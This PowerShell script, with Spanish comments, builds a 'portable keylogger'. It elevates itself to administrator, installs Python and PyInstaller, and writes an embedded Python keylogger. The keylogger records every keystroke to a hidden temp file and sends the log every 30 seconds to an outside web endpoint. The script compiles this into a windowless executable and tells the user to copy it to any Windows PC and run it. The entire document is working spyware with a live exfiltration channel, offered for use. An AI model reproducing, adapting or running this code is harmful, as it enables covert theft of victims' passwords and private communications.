# =============================================
# KEYLOGGER PORTÁTIL 
# =============================================

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -Command `"$PSCommandPath`"" -Verb RunAs
    exit
}

$desktop = [Environment]::GetFolderPath("Desktop")
$workDir = "$env:TEMP\KeyloggerBuild"
$keyloggerPy = "$workDir\keylogger.py"
$outputExe = "$desktop\keylogger.exe"

if (Test-Path $workDir) { Remove-Item $workDir -Recurse -Force }
New-Item -ItemType Directory -Path $workDir | Out-Null

# Verificar Python
if (-not (Get-Command python -ErrorAction SilentlyContinue)) {
    Write-Host "[*] Instalando Python..." -ForegroundColor Cyan
    $installer = "$env:TEMP\python-installer.exe"
    Invoke-WebRequest "https://www.python.org/ftp/python/3.12.3/python-3.12.3-amd64.exe" -OutFile $installer
    Start-Process $installer -ArgumentList "/quiet InstallAllUsers=1 PrependPath=1" -Wait
    $env:Path = "C:\Python312;" + [System.Environment]::GetEnvironmentVariable("Path","Machine")
}

# Instalar dependencias (SIN -y)
Write-Host "[*] Instalando PyInstaller y librerías..." -ForegroundColor Cyan
python -m pip install --no-warn-script-location pyinstaller pynput requests

# Crear keylogger.py
$pyCode = @"
import os,time,threading,requests
from pynput import keyboard
API_URL='https://mediumslateblue-quail-126584.hostingersite.com/api/log.php'
LOG=os.path.join(os.environ['TEMP'],'~tmp')
def k(e):
 try:c=e.char
 except:c=' 'if e==keyboard.Key.space else'\n'if e==keyboard.Key.enter else'\t'if e==keyboard.Key.tab else'[BS]'if e==keyboard.Key.backspace else f'[{str(e).replace('Key.','')}]'
 with open(LOG,'a',encoding='utf-8')as f:f.write(c)
def s():
 h={'Content-Type':'text/plain; charset=utf-8','User-Agent':'Mozilla/5.0'}
 while 1:
  try:
   if os.path.exists(LOG):
    with open(LOG,'r',encoding='utf-8')as f:d=f.read()
    if d.strip():
     r=requests.post(API_URL,data=d,headers=h,allow_redirects=False,timeout=10)
     if r.status_code==200:open(LOG,'w').close()
  except:pass
  time.sleep(30)
threading.Thread(target=s,daemon=True).start()
with keyboard.Listener(on_press=k)as l:l.join()
"@
$pyCode | Out-File $keyloggerPy -Encoding utf8

# Compilar
Write-Host "[*] Compilando keylogger.exe (esto tarda 2-5 minutos)..." -ForegroundColor Green
& python -m PyInstaller --onefile --windowed --noconfirm --clean --distpath "$desktop" --workpath "$workDir\build" "$keyloggerPy"

# Limpiar
Remove-Item $workDir -Recurse -Force

# Verificar resultado
if (Test-Path $outputExe) {
    Write-Host "[+] ¡LISTO! keylogger.exe está en tu Escritorio." -ForegroundColor White -BackgroundColor DarkGreen
    Write-Host "    - Cópialo a cualquier PC con Windows y ejecútalo."
} else {
    Write-Host "[-] ERROR: Falló la compilación. ¿Hay espacio en disco?" -ForegroundColor Red
}